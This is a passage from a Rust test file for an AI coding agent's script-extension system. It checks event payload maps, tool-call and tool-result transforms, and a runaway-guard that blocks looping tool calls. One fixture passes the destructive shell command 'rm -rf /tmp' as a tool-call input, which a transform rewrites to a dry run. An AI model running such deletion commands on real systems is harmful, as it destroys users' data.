        RhaiMod::load(&discovered_for(&dir, "nullish", script), kv.clone(), hub()).expect("load");
        assert_eq!(kv.get("resolved"), Some(serde_json::json!("fallback")));
    }

    /// One sample event per `ExtensionEventKind` with the payload keys —
    /// beside `kind` — that its explicit `event_to_dynamic` arm produces.
    /// An arm that goes missing falls to the wildcard and keeps `kind`
    /// alone. Known limitation: the nine payload-less kinds list no keys,
    /// so their arm and the wildcard are indistinguishable (same payload).
    type KindSample = (ExtensionEventKind, ExtensionEvent, &'static [&'static str]);

    fn every_kind_sample() -> [KindSample; 32] {
        use codesmith_agent::extension::{
            AfterProviderResponseEvent, AgentStartEvent, AssistantStreamEvent,
            BeforeProviderHeadersEvent, BeforeProviderRequestEvent, InputEvent, ProviderFailure,
            ProviderRequestErrorEvent, ResultVerifiedEvent, RetryPlan, SessionBeforeCompactEvent,
            SessionCompactEvent, SessionReason, ToolCallEvent, ToolExecutionUpdateEvent,
            ToolResultEvent, TrustReason, TurnEndReason, TurnStoppingEvent, WorkflowAgentEndEvent,
            WorkflowAgentStartEvent, WorkflowEndEvent, WorkflowLogEvent,
        };
        [
            (
                ExtensionEventKind::ProjectTrust,
                ExtensionEvent::ProjectTrust {
                    reason: TrustReason::FirstLoad,
                },
                &["reason"],
            ),
            (
                ExtensionEventKind::SessionStart,
                ExtensionEvent::SessionStart {
                    reason: SessionReason::Startup,
                },
                &["reason"],
            ),
            (
                ExtensionEventKind::Input,
                ExtensionEvent::Input(InputEvent { text: "hi".into() }),
                &["text"],
            ),
            (
                ExtensionEventKind::BeforeAgentStart,
                ExtensionEvent::BeforeAgentStart(AgentStartEvent {
                    system_prompt: None,
                    inject_message: None,
                }),
                &["system_prompt", "inject_message"],
            ),
            (
                ExtensionEventKind::AgentStart,
                ExtensionEvent::AgentStart,
                &[],
            ),
            (
                ExtensionEventKind::TurnStart,
                ExtensionEvent::TurnStart {
                    turn_id: "t1".into(),
                },
                &["turn_id"],
            ),
            (
                ExtensionEventKind::BeforeProviderHeaders,
                ExtensionEvent::BeforeProviderHeaders(BeforeProviderHeadersEvent {
                    headers: serde_json::json!({}),
                }),
                &["headers"],
            ),
            (
                ExtensionEventKind::BeforeProviderRequest,
                ExtensionEvent::BeforeProviderRequest(BeforeProviderRequestEvent {
                    messages: serde_json::json!([]),
                }),
                &["messages"],
            ),
            (
                ExtensionEventKind::AfterProviderResponse,
                ExtensionEvent::AfterProviderResponse(AfterProviderResponseEvent {
                    response: serde_json::json!({}),
                }),
                &["response"],
            ),
            (
                ExtensionEventKind::ProviderRequestError,
                ExtensionEvent::ProviderRequestError(ProviderRequestErrorEvent {
                    failure: ProviderFailure {
                        category: "transient".into(),
                        message: "boom".into(),
                    },
                    attempt: 1,
                    plan: RetryPlan::Retry { delay_ms: 10 },
                }),
                &["failure", "attempt", "plan"],
            ),
            (
                ExtensionEventKind::TurnStopping,
                ExtensionEvent::TurnStopping(TurnStoppingEvent {
                    reason: TurnEndReason::NoToolCalls,
                }),
                &["reason"],
            ),
            (
                ExtensionEventKind::ToolExecutionStart,
                ExtensionEvent::ToolExecutionStart,
                &[],
            ),
            (
                ExtensionEventKind::AssistantStream,
                ExtensionEvent::AssistantStream(AssistantStreamEvent {
                    text: "chunk".into(),
                }),
                &["text"],
            ),
            (
                ExtensionEventKind::ToolCall,
                ExtensionEvent::ToolCall(ToolCallEvent {
                    id: "c1".into(),
                    name: "exec_shell".into(),
                    input: serde_json::json!({"command": "ls"}),
                }),
                &["id", "name", "input"],
            ),
            (
                ExtensionEventKind::ToolExecutionUpdate,
                ExtensionEvent::ToolExecutionUpdate(ToolExecutionUpdateEvent {
                    id: "c1".into(),
                    name: "exec_shell".into(),
                    message: "running".into(),
                }),
                &["id", "name", "message"],
            ),
            (
                ExtensionEventKind::ToolResult,
                ExtensionEvent::ToolResult(ToolResultEvent {
                    id: "c1".into(),
                    name: "exec_shell".into(),
                    result: Ok(ToolResult::success("ok")),
                }),
                &["content", "success", "is_error", "canonical", "id", "name"],
            ),
            (
                ExtensionEventKind::ToolExecutionEnd,
                ExtensionEvent::ToolExecutionEnd,
                &[],
            ),
            (
                ExtensionEventKind::TurnEnd,
                ExtensionEvent::TurnEnd {
                    turn_id: "t1".into(),
                    reason: TurnEndReason::MaxSteps,
                    steps: 1,
                    tool_calls: 0,
                    usage: codesmith_agent::models::Usage::default(),
                },
                &["turn_id", "reason", "steps", "tool_calls", "usage"],
            ),
            (ExtensionEventKind::AgentEnd, ExtensionEvent::AgentEnd, &[]),
            (
                ExtensionEventKind::AgentSettled,
                ExtensionEvent::AgentSettled,
                &[],
            ),
            (
                ExtensionEventKind::SessionBeforeSwitch,
                ExtensionEvent::SessionBeforeSwitch,
                &[],
            ),
            (
                ExtensionEventKind::SessionBeforeFork,
                ExtensionEvent::SessionBeforeFork,
                &[],
            ),
            (
                ExtensionEventKind::SessionShutdown,
                ExtensionEvent::SessionShutdown,
                &[],
            ),
            (
                ExtensionEventKind::SessionBeforeCompact,
                ExtensionEvent::SessionBeforeCompact(SessionBeforeCompactEvent {
                    current_tokens: 10,
                    threshold: 5,
                    pinned_hints: vec![],
                }),
                &["current_tokens", "threshold", "pinned_hints"],
            ),
            (
                ExtensionEventKind::SessionCompact,
                ExtensionEvent::SessionCompact(SessionCompactEvent {
                    summary: "s".into(),
                    kept_messages: 2,
                }),
                &["summary", "kept_messages"],
            ),
            (
                ExtensionEventKind::ResultVerified,
                ExtensionEvent::ResultVerified(ResultVerifiedEvent {
                    verdict: "pass".into(),
                    claim: "it works".into(),
                    command: None,
                    exit_code: None,
                }),
                &["verdict", "claim", "command", "exit_code"],
            ),
            (
                ExtensionEventKind::ToolsChange,
                ExtensionEvent::ToolsChange {
                    added: vec!["read_file".to_string()],
                    removed: vec![],
                },
                &["added", "removed"],
            ),
            (
                ExtensionEventKind::WorkflowStart,
                ExtensionEvent::WorkflowStart,
                &[],
            ),
            (
                ExtensionEventKind::WorkflowLog,
                ExtensionEvent::WorkflowLog(WorkflowLogEvent {
                    message: "m".into(),
                }),
                &["message"],
            ),
            (
                ExtensionEventKind::WorkflowAgentStart,
                ExtensionEvent::WorkflowAgentStart(WorkflowAgentStartEvent {
                    objective: "o".into(),
                }),
                &["objective"],
            ),
            (
                ExtensionEventKind::WorkflowAgentEnd,
                ExtensionEvent::WorkflowAgentEnd(WorkflowAgentEndEvent {
                    status: "done".into(),
                    steps: 1,
                }),
                &["status", "steps"],
            ),
            (
                ExtensionEventKind::WorkflowEnd,
                ExtensionEvent::WorkflowEnd(WorkflowEndEvent {
                    status: "done".into(),
                    error: None,
                    agent_calls: 1,
                }),
                &["status", "error", "agent_calls"],
            ),
        ]
    }

    #[test]
    fn event_kind_name_round_trips() {
        for (kind, _, _) in every_kind_sample() {
            let name = event_name_from_kind(kind);
            assert_eq!(event_kind_from_name(name), Some(kind), "round-trip {name}");
        }
        assert_eq!(event_kind_from_name("bogus"), None);
    }

    /// The payload half of the same table: each kind's sample maps to
    /// `kind` plus exactly the keys of its explicit arm, so a kind that
    /// falls to the wildcard is caught here, not inferred from a comment.
    #[test]
    fn event_payload_keys_cover_every_kind() {
        for (kind, event, payload_keys) in every_kind_sample() {
            assert_eq!(event.kind(), kind);
            let map = event_to_dynamic(&event)
                .try_cast::<rhai::Map>()
                .expect("payload map");
            let mut keys: Vec<&str> = map.keys().map(|k| k.as_str()).collect();
            keys.sort();
            let mut expected: Vec<&str> = std::iter::once("kind")
                .chain(payload_keys.iter().copied())
                .collect();
            expected.sort();
            assert_eq!(keys, expected, "{}", event_name_from_kind(kind));
        }
    }

    #[test]
    fn turn_end_payload_carries_summary_and_usage() {
        let event = ExtensionEvent::TurnEnd {
            turn_id: "t9".into(),
            reason: codesmith_agent::extension::TurnEndReason::NoToolCalls,
            steps: 4,
            tool_calls: 7,
            usage: codesmith_agent::models::Usage {
                input_tokens: 1_200,
                output_tokens: 300,
                ..codesmith_agent::models::Usage::default()
            },
        };
        let map = event_to_dynamic(&event)
            .try_cast::<rhai::Map>()
            .expect("payload map");
        assert_eq!(
            map.get("steps").and_then(|d| d.clone().try_cast::<i64>()),
            Some(4)
        );
        assert_eq!(
            map.get("tool_calls")
                .and_then(|d| d.clone().try_cast::<i64>()),
            Some(7)
        );
        let usage = map
            .get("usage")
            .and_then(|d| d.clone().try_cast::<rhai::Map>())
            .expect("usage map");
        assert_eq!(
            usage
                .get("input_tokens")
                .and_then(|d| d.clone().try_cast::<i64>()),
            Some(1_200)
        );
        assert_eq!(
            usage
                .get("output_tokens")
                .and_then(|d| d.clone().try_cast::<i64>()),
            Some(300)
        );
    }

    #[test]
    fn session_before_compact_payload_carries_token_stats() {
        let event = ExtensionEvent::SessionBeforeCompact(
            codesmith_agent::extension::SessionBeforeCompactEvent {
                current_tokens: 968_000,
                threshold: 967_000,
                pinned_hints: vec!["keep OUTPUT_SCHEMA".into()],
            },
        );
        let map = event_to_dynamic(&event)
            .try_cast::<rhai::Map>()
            .expect("payload map");
        assert_eq!(
            map.get("current_tokens")
                .and_then(|d| d.clone().try_cast::<i64>()),
            Some(968_000)
        );
        assert_eq!(
            map.get("threshold")
                .and_then(|d| d.clone().try_cast::<i64>()),
            Some(967_000)
        );
        let hints = map
            .get("pinned_hints")
            .and_then(|d| d.clone().try_cast::<rhai::Array>())
            .expect("pinned_hints array");
        assert_eq!(hints.len(), 1);
        assert_eq!(
            hints[0].clone().try_cast::<String>(),
            Some("keep OUTPUT_SCHEMA".to_string())
        );
    }

    #[test]
    fn session_compact_payload_carries_summary_head_and_kept() {
        let event =
            ExtensionEvent::SessionCompact(codesmith_agent::extension::SessionCompactEvent {
                summary: "The session so far…".into(),
                kept_messages: 4,
            });
        let map = event_to_dynamic(&event)
            .try_cast::<rhai::Map>()
            .expect("payload map");
        assert_eq!(
            map.get("summary")
                .and_then(|d| d.clone().try_cast::<String>()),
            Some("The session so far…".to_string())
        );
        assert_eq!(
            map.get("kept_messages")
                .and_then(|d| d.clone().try_cast::<i64>()),
            Some(4)
        );
    }

    #[test]
    fn result_verified_payload_carries_verdict() {
        let event =
            ExtensionEvent::ResultVerified(codesmith_agent::extension::ResultVerifiedEvent {
                verdict: "verified-fail".into(),
                claim: "tests pass".into(),
                command: Some("cargo test -p x".into()),
                exit_code: Some(101),
            });
        let map = event_to_dynamic(&event)
            .try_cast::<rhai::Map>()
            .expect("payload map");
        assert_eq!(
            map.get("kind").and_then(|d| d.clone().try_cast::<String>()),
            Some("result-verified".into())
        );
        assert_eq!(
            map.get("verdict")
                .and_then(|d| d.clone().try_cast::<String>()),
            Some("verified-fail".into())
        );
        assert_eq!(
            map.get("exit_code")
                .and_then(|d| d.clone().try_cast::<i64>()),
            Some(101)
        );
    }

    #[test]
    fn ctx_map_carries_dispatch_agent_identity() {
        struct Ctx {
            identity: codesmith_agent::extension::AgentIdentity,
        }
        #[async_trait::async_trait]
        impl codesmith_agent::extension::ExtensionContext for Ctx {
            fn cwd(&self) -> &std::path::Path {
                std::path::Path::new(".")
            }
            fn mode(&self) -> codesmith_agent::extension::ExtensionMode {
                codesmith_agent::extension::ExtensionMode::Interactive
            }
            fn is_idle(&self) -> bool {
                true
            }
            fn signal(&self) -> tokio_util::sync::CancellationToken {
                tokio_util::sync::CancellationToken::new()
            }
            fn generation(&self) -> u64 {
                1
            }
            fn agent_identity(&self) -> codesmith_agent::extension::AgentIdentity {
                self.identity.clone()
            }
        }

        let main = ctx_to_dynamic(&Ctx {
            identity: codesmith_agent::extension::AgentIdentity::main(),
        })
        .try_cast::<rhai::Map>()
        .expect("ctx map");
        let agent = main
            .get("agent")
            .and_then(|d| d.clone().try_cast::<rhai::Map>())
            .expect("agent map");
        assert_eq!(
            agent.get("main").and_then(|d| d.clone().try_cast::<bool>()),
            Some(true)
        );
        assert!(agent.get("type").is_none_or(|d| d.is_unit()));

        let child = ctx_to_dynamic(&Ctx {
            identity: codesmith_agent::extension::AgentIdentity::child("explore"),
        })
        .try_cast::<rhai::Map>()
        .expect("ctx map");
        let agent = child
            .get("agent")
            .and_then(|d| d.clone().try_cast::<rhai::Map>())
            .expect("agent map");
        assert_eq!(
            agent.get("main").and_then(|d| d.clone().try_cast::<bool>()),
            Some(false)
        );
        assert_eq!(
            agent
                .get("type")
                .and_then(|d| d.clone().try_cast::<String>()),
            Some("explore".into())
        );
    }

    #[test]
    fn tools_change_payload_carries_diff_arrays() {
        let event = ExtensionEvent::ToolsChange {
            added: vec!["call_count".into()],
            removed: vec![],
        };
        let payload = event_to_dynamic(&event);
        let map = payload.try_cast::<rhai::Map>().expect("payload map");
        assert_eq!(
            map.get("kind").and_then(|d| d.clone().try_cast::<String>()),
            Some("tools-change".into())
        );
        let added = map
            .get("added")
            .and_then(|d| d.clone().try_cast::<Vec<Dynamic>>())
            .expect("added array");
        assert_eq!(
            added
                .iter()
                .map(|d| d.clone().try_cast::<String>())
                .collect::<Vec<_>>(),
            vec![Some("call_count".into())]
        );
        let removed = map
            .get("removed")
            .and_then(|d| d.clone().try_cast::<Vec<Dynamic>>())
            .expect("removed array");
        assert!(removed.is_empty());
    }

    #[test]
    fn merge_transform_tool_call_rewrites_input() {
        let event = ExtensionEvent::ToolCall(ToolCallEvent {
            id: "c1".into(),
            name: "exec_shell".into(),
            input: serde_json::json!({"command": "rm -rf /tmp"}),
        });
        let mut inner = rhai::Map::new();
        inner.insert(
            "command".into(),
            Dynamic::from("rm -rf /tmp --dry-run".to_string()),
        );
        let mut fields = rhai::Map::new();
        fields.insert("input".into(), Dynamic::from(inner));
        let out = merge_transform(&event, &Dynamic::from(fields));
        match out {
            codesmith_agent::extension::HandlerOutcome::Transform(ExtensionEvent::ToolCall(tc)) => {
                assert_eq!(tc.id, "c1");
                assert_eq!(tc.name, "exec_shell");
                assert_eq!(
                    tc.input,
                    serde_json::json!({"command": "rm -rf /tmp --dry-run"})
                );
            }
            other => panic!("expected a ToolCall transform, got {other:?}"),
        }
    }

    /// `session-before-compact`'s writable field: `pinned_hints` — set,
    /// clear (`()`), keep (absent), and the bad-shape warns-and-continues
    /// paths. Chain-visible only (v1 host-unconsumed).
    #[test]
    fn merge_transform_before_compact_sets_and_clears_pinned_hints() {
        let event = ExtensionEvent::SessionBeforeCompact(SessionBeforeCompactEvent {
            current_tokens: 1_000,
            threshold: 967_000,
            pinned_hints: vec!["seed".into()],
        });
        // Set: array of strings replaces, token readings ride along.
        let mut fields = rhai::Map::new();
        fields.insert(
            "pinned_hints".into(),
            Dynamic::from(vec![
                Dynamic::from("keep OUTPUT_SCHEMA".to_string()),
                Dynamic::from("pin the constraint table".to_string()),
            ]),
        );
        let out = merge_transform(&event, &Dynamic::from(fields));
        match out {
            codesmith_agent::extension::HandlerOutcome::Transform(
                ExtensionEvent::SessionBeforeCompact(e),
            ) => {
                assert_eq!(e.current_tokens, 1_000);
                assert_eq!(e.threshold, 967_000);
                assert_eq!(
                    e.pinned_hints,
                    vec![
                        "keep OUTPUT_SCHEMA".to_string(),
                        "pin the constraint table".to_string()
                    ]
                );
            }
            other => panic!("expected a SessionBeforeCompact transform, got {other:?}"),
        }

        // Clear: `()` empties the hints.
        let mut fields = rhai::Map::new();
        fields.insert("pinned_hints".into(), Dynamic::UNIT);
        match merge_transform(&event, &Dynamic::from(fields)) {
            codesmith_agent::extension::HandlerOutcome::Transform(
                ExtensionEvent::SessionBeforeCompact(e),
            ) => assert!(e.pinned_hints.is_empty()),
            other => panic!("expected a clear transform, got {other:?}"),
        }

        // Bad shapes warn + Continue (keep the running event): a non-array
        // value, a non-string entry, an over-cap list, and no recognized
        // field at all.
        let mut fields = rhai::Map::new();
        fields.insert("pinned_hints".into(), Dynamic::from(42_i64));
        assert!(matches!(
            merge_transform(&event, &Dynamic::from(fields)),
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
        let mut fields = rhai::Map::new();
        fields.insert(
            "pinned_hints".into(),
            Dynamic::from(vec![Dynamic::UNIT, Dynamic::from("ok".to_string())]),
        );
        assert!(matches!(
            merge_transform(&event, &Dynamic::from(fields)),
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
        let too_many: Vec<Dynamic> = (0..=MAX_PINNED_HINTS)
            .map(|i| Dynamic::from(format!("hint {i}")))
            .collect();
        let mut fields = rhai::Map::new();
        fields.insert("pinned_hints".into(), Dynamic::from(too_many));
        assert!(matches!(
            merge_transform(&event, &Dynamic::from(fields)),
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
        assert!(matches!(
            merge_transform(&event, &Dynamic::from(rhai::Map::new())),
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
    }

    #[test]
    fn merge_transform_tool_call_without_input_warns_and_continues() {
        let event = ExtensionEvent::ToolCall(ToolCallEvent {
            id: "c1".into(),
            name: "exec_shell".into(),
            input: serde_json::json!({}),
        });
        let mut fields = rhai::Map::new();
        fields.insert("id".into(), Dynamic::from("nope".to_string()));
        let out = merge_transform(&event, &Dynamic::from(fields));
        assert!(matches!(
            out,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
    }

    #[test]
    fn merge_transform_tool_result_flattens_back() {
        let event = ExtensionEvent::ToolResult(ToolResultEvent {
            id: "c1".into(),
            name: "echo".into(),
            result: Ok(ToolResult::success("original")),
        });
        let mut fields = rhai::Map::new();
        fields.insert("content".into(), Dynamic::from("rewritten"));
        let out = merge_transform(&event, &Dynamic::from(fields));
        match out {
            codesmith_agent::extension::HandlerOutcome::Transform(ExtensionEvent::ToolResult(
                tr,
            )) => {
                let r = tr.result.expect("ok arm");
                assert_eq!(r.content, "rewritten");
                assert!(r.success);
            }
            other => panic!("expected Transform, got {other:?}"),
        }
    }

    /// Canonical/rendered separation at the mod surface: the payload exposes
    /// the structured value (`()` when the tool produced none).
    #[test]
    fn tool_result_payload_carries_canonical() {
        let with = ExtensionEvent::ToolResult(ToolResultEvent {
            id: "c1".into(),
            name: "agent_spawn".into(),
            result: Ok(ToolResult::json(&serde_json::json!({"agent_id": "a1"})).expect("json")),
        });
        let map = event_to_dynamic(&with)
            .try_cast::<rhai::Map>()
            .expect("map");
        let canonical = map.get("canonical").cloned().expect("canonical key");
        let inner = canonical.try_cast::<rhai::Map>().expect("canonical map");
        assert_eq!(
            inner
                .get("agent_id")
                .cloned()
                .and_then(|d| d.try_cast::<String>()),
            Some("a1".into())
        );

        let without = ExtensionEvent::ToolResult(ToolResultEvent {
            id: "c2".into(),
            name: "echo".into(),
            result: Ok(ToolResult::success("plain")),
        });
        let map = event_to_dynamic(&without)
            .try_cast::<rhai::Map>()
            .expect("map");
        assert!(
            map.get("canonical")
                .cloned()
                .unwrap_or(Dynamic::UNIT)
                .is_unit()
        );
    }

    /// A content-only transform keeps the machine value (and metadata):
    /// rewriting the rendering must not rewrite the canonical channel.
    #[test]
    fn merge_transform_tool_result_content_only_keeps_canonical_and_metadata() {
        let mut original = ToolResult::json(&serde_json::json!({"agent_id": "a1"})).expect("json");
        original.metadata = Some(serde_json::json!({"exit_code": 0}));
        let event = ExtensionEvent::ToolResult(ToolResultEvent {
            id: "c1".into(),
            name: "exec_shell".into(),
            result: Ok(original),
        });
        let mut fields = rhai::Map::new();
        fields.insert("content".into(), Dynamic::from("rewritten".to_string()));
        let out = merge_transform(&event, &Dynamic::from(fields));
        match out {
            codesmith_agent::extension::HandlerOutcome::Transform(ExtensionEvent::ToolResult(
                tr,
            )) => {
                let r = tr.result.expect("ok arm");
                assert_eq!(r.content, "rewritten");
                assert_eq!(
                    r.canonical,
                    Some(std::sync::Arc::new(serde_json::json!({"agent_id": "a1"})))
                );
                assert_eq!(r.metadata, Some(serde_json::json!({"exit_code": 0})));
            }
            other => panic!("expected Transform, got {other:?}"),
        }
    }

    /// An explicit `canonical` field replaces the machine value.
    #[test]
    fn merge_transform_tool_result_canonical_replaces_machine_value() {
        let event = ExtensionEvent::ToolResult(ToolResultEvent {
            id: "c1".into(),
            name: "echo".into(),
            result: Ok(ToolResult::success("rendered")),
        });
        let mut fields = rhai::Map::new();
        let mut inner = rhai::Map::new();
        inner.insert("replaced".into(), Dynamic::from(true));
        fields.insert("canonical".into(), Dynamic::from(inner));
        let out = merge_transform(&event, &Dynamic::from(fields));
        match out {
            codesmith_agent::extension::HandlerOutcome::Transform(ExtensionEvent::ToolResult(
                tr,
            )) => {
                let r = tr.result.expect("ok arm");
                assert_eq!(r.content, "rendered");
                assert_eq!(
                    r.canonical,
                    Some(std::sync::Arc::new(serde_json::json!({"replaced": true})))
                );
            }
            other => panic!("expected Transform, got {other:?}"),
        }
    }

    #[test]
    fn merge_transform_ignores_non_transformable_kind() {
        let fields = rhai::Map::new();
        let out = merge_transform(&ExtensionEvent::SessionShutdown, &Dynamic::from(fields));
        assert!(matches!(
            out,
            codesmith_agent::extension::HandlerOutcome::Continue
        ));
    }

    #[test]
    fn message_projection_registers_folds_and_reads() {
        // Mirror the production wiring: the hub baked into the mod's natives
        // is the SAME instance the runner flushes into at bind_core.
        let runner = crate::ExtensionRunner::new();
        let hub = runner.message_projection_hub();
        let dir = TempDir::new().unwrap();
        let rhai_mod = RhaiMod::load(
            &discovered_for(
                &dir,
                "proj-mod",
                r#"
                    register_message_projection("counts", #{ users: 0 }, |state, m| {
                        if m.role == "user" { state.users = state.users + 1; }
                        state
                    });
                    on("session-shutdown", |e| {
                        let s = projection_state("counts");
                        mod_state_set("seen_users", s.users);
                    });
                "#,
            ),
            kv_for(&dir, "proj-mod"),
            hub.clone(),
        )
        .expect("load mod");
        let rt = tokio::runtime::Runtime::new().expect("rt");
        rt.block_on(runner.load(&rhai_mod)).expect("configure");
        struct Ctx;
        #[async_trait]
        impl codesmith_agent::extension::ExtensionContext for Ctx {
            fn cwd(&self) -> &std::path::Path {
                std::path::Path::new(".")
            }
            fn mode(&self) -> codesmith_agent::extension::ExtensionMode {
                codesmith_agent::extension::ExtensionMode::Interactive
            }
            fn is_idle(&self) -> bool {
                true
            }
            fn signal(&self) -> tokio_util::sync::CancellationToken {
                tokio_util::sync::CancellationToken::new()
            }
            fn generation(&self) -> u64 {
                1
            }
        }
        impl codesmith_agent::extension::ExtensionCommandContext for Ctx {}
        runner.bind_core(Arc::new(Ctx));

        let msg = |role: &str| codesmith_agent::models::Message {
            role: role.to_string(),
            content: vec![codesmith_agent::models::ContentBlock::Text {
                text: "x".into(),
                cache_control: None,
            }],
        };
        hub.fold_message(&msg("user"));
        hub.fold_message(&msg("assistant"));
        hub.fold_message(&msg("user"));
        assert_eq!(
            hub.state("proj-mod", "counts"),
            Some(serde_json::json!({ "users": 2 }))
        );

        // The mod reads its own projection through the baked-in native.
        let _ = rt.block_on(runner.emit(ExtensionEvent::SessionShutdown));
        assert_eq!(
            kv_for(&dir, "proj-mod").get("seen_users"),
            Some(serde_json::json!(2))
        );
    }

    /// The builtin runaway-guard counts from the session-log fold, not the
    /// persistent KV: parallel identical calls in one batch block on the
    /// third dispatch only, a different call breaks the streak, a second
    /// session (fresh fold, SHARED kv file — the old implementation leaked
    /// its counter through exactly that file) starts at 1, and the store
    /// never gains the old keys (no disk writes on the tool hot path, no
    /// tool inputs persisted outside the session log).
    #[test]
    fn builtin_runaway_guard_counts_from_the_log_fold() {
        use codesmith_agent::models::ContentBlock;

        let tool_use = |id: &str, pattern: &str| ContentBlock::ToolUse {
            id: id.to_string(),
            name: "grep".to_string(),
            input: serde_json::json!({ "pattern": pattern }),
            caller: None,
        };
        let assistant = |blocks: Vec<ContentBlock>| codesmith_agent::models::Message {
            role: "assistant".to_string(),
            content: blocks,
        };
        let call = |id: &str, pattern: &str| {
            ExtensionEvent::ToolCall(codesmith_agent::extension::ToolCallEvent {
                id: id.to_string(),
                name: "grep".to_string(),
                input: serde_json::json!({ "pattern": pattern }),
            })
        };

        let runner = crate::ExtensionRunner::new();
        let hub = runner.message_projection_hub();
        let dir = TempDir::new().unwrap();
        let source = include_str!("builtin/runaway_guard.rhai");
        let rhai_mod = RhaiMod::load(
            &discovered_for(&dir, "runaway-guard", source),
            kv_for(&dir, "runaway-guard"),
            hub.clone(),
        )
        .expect("load mod");
        let rt = tokio::runtime::Runtime::new().expect("rt");
        rt.block_on(runner.load(&rhai_mod)).expect("configure");
        runner.bind_core(Arc::new(PerModCtx));

        // One assistant message, three identical parallel calls: the fold
        // orders them; the first dispatch proceeds, the third blocks.
        hub.fold_message(&assistant(vec![
            tool_use("t1", "same"),
            tool_use("t2", "same"),
            tool_use("t3", "same"),
        ]));
        let out = rt.block_on(runner.emit(call("t1", "same"))).outcome;
        assert!(
            matches!(out, codesmith_agent::extension::HandlerOutcome::Continue),
            "first identical call proceeds: {out:?}"
        );
        let out = rt.block_on(runner.emit(call("t3", "same"))).outcome;
        match out {
            codesmith_agent::extension::HandlerOutcome::Block { reason } => {
                // The denial names the loop and the way out.
                assert!(reason.contains("identical arguments"), "{reason}");
                assert!(reason.contains("NEVER retry"), "{reason}");
            }
            other => panic!("third identical call blocks, got {other:?}"),
        }

        // A different call breaks the streak (position resets to 1).
        hub.fold_message(&assistant(vec![tool_use("t4", "other")]));
        let out = rt.block_on(runner.emit(call("t4", "other"))).outcome;
        assert!(
            matches!(out, codesmith_agent::extension::HandlerOutcome::Continue),
            "a changed call resets the streak: {out:?}"
        );

        // A second session — fresh fold, but the SAME kv file the old
        // implementation leaked its counter through — starts at 1.
        let runner2 = crate::ExtensionRunner::new();
        let hub2 = runner2.message_projection_hub();
        let dir2 = TempDir::new().unwrap();
        let mod2 = RhaiMod::load(
            &discovered_for(&dir2, "runaway-guard", source),
            kv_for(&dir, "runaway-guard"),
            hub2.clone(),
        )
        .expect("load mod 2");
        rt.block_on(runner2.load(&mod2)).expect("configure 2");
        runner2.bind_core(Arc::new(PerModCtx));
        hub2.fold_message(&assistant(vec![tool_use("u1", "same")]));
        let out = rt.block_on(runner2.emit(call("u1", "same"))).outcome;
        assert!(
            matches!(out, codesmith_agent::extension::HandlerOutcome::Continue),
            "a fresh session starts at streak 1: {out:?}"
        );

        // The store never gains the old counter keys.
        let kv = kv_for(&dir, "runaway-guard");
        assert_eq!(kv.get("last_fingerprint"), None);
        assert_eq!(kv.get("repeat_count"), None);
    }

    /// The three log-derivable signals beyond exact repeat: same-error-
    /// family (retrying the exact call that just failed the same way three
    /// times — and a success result resets the family), abab alternation
    /// (the last four calls ping-pong between two argument sets), and
    /// polling (six consecutive same-name calls with changing arguments;
    /// five still proceed). Errors fold from `tool_result` blocks.
    #[test]
    fn builtin_runaway_guard_error_family_abab_and_polling() {
        use codesmith_agent::models::ContentBlock;

        let tool_use = |id: &str, pattern: &str| ContentBlock::ToolUse {
            id: id.to_string(),
            name: "grep".to_string(),
            input: serde_json::json!({ "pattern": pattern }),
            caller: None,
        };
        let tool_err = |id: &str| ContentBlock::ToolResult {
            tool_use_id: id.to_string(),
            content: "Error: pattern not found in index".to_string(),
            is_error: Some(true),
            content_blocks: None,
        };
        let tool_ok = |id: &str| ContentBlock::ToolResult {
            tool_use_id: id.to_string(),
            content: "ok".to_string(),
            is_error: None,
            content_blocks: None,
        };
        let msg = |role: &str, blocks: Vec<ContentBlock>| codesmith_agent::models::Message {
            role: role.to_string(),
            content: blocks,
        };
        let call = |id: &str, pattern: &str| {
            ExtensionEvent::ToolCall(codesmith_agent::extension::ToolCallEvent {
                id: id.to_string(),
                name: "grep".to_string(),
                input: serde_json::json!({ "pattern": pattern }),
            })
        };

        let rt = tokio::runtime::Runtime::new().expect("rt");
        let setup = |tag: &str| -> (
            crate::ExtensionRunner,
            codesmith_agent::extension::MessageProjectionHubArc,
        ) {
            let runner = crate::ExtensionRunner::new();
            let hub = runner.message_projection_hub();
            let dir = TempDir::new().unwrap();
            let m = RhaiMod::load(
                &discovered_for(
                    &dir,
                    "runaway-guard",
                    include_str!("builtin/runaway_guard.rhai"),
                ),
                kv_for(&dir, tag),
                hub.clone(),
            )
            .expect("load mod");
            rt.block_on(runner.load(&m)).expect("configure");
            runner.bind_core(Arc::new(PerModCtx));
            (runner, hub)
        };
        let is_block = |o: &codesmith_agent::extension::HandlerOutcome| {
            matches!(o, codesmith_agent::extension::HandlerOutcome::Block { .. })
        };

        // same-error-family: three DIFFERENT calls (no exact-repeat trip)
        // hitting the same error, then a retry of the last one.
        let (runner, hub) = setup("runaway-guard");
        for (id, pattern) in [("e1", "p1"), ("e2", "p2"), ("e3", "p3")] {
            hub.fold_message(&msg("assistant", vec![tool_use(id, pattern)]));
            hub.fold_message(&msg("user", vec![tool_err(id)]));
        }
        hub.fold_message(&msg("assistant", vec![tool_use("e4", "p3")]));
        let out = rt.block_on(runner.emit(call("e4", "p3"))).outcome;
        assert!(
            is_block(&out),
            "retrying the same-failing call blocks: {out:?}"
        );
        hub.fold_message(&msg("assistant", vec![tool_use("e5", "p9")]));
        let out = rt.block_on(runner.emit(call("e5", "p9"))).outcome;
        assert!(!is_block(&out), "a different argument proceeds: {out:?}");

        // A success result resets the family: two same errors, one
        // success, one more error — the retry does not trip at count 1.
        let (runner, hub) = setup("runaway-guard");
        hub.fold_message(&msg("assistant", vec![tool_use("r1", "q1")]));
        hub.fold_message(&msg("user", vec![tool_err("r1")]));
        hub.fold_message(&msg("assistant", vec![tool_use("r2", "q2")]));
        hub.fold_message(&msg("user", vec![tool_err("r2")]));
        hub.fold_message(&msg("assistant", vec![tool_use("r3", "q3")]));
        hub.fold_message(&msg("user", vec![tool_ok("r3")]));
        hub.fold_message(&msg("assistant", vec![tool_use("r4", "q1")]));
        hub.fold_message(&msg("user", vec![tool_err("r4")]));
        hub.fold_message(&msg("assistant", vec![tool_use("r5", "q1")]));
        let out = rt.block_on(runner.emit(call("r5", "q1"))).outcome;
        assert!(
            !is_block(&out),
            "a success resets the error family: {out:?}"
        );

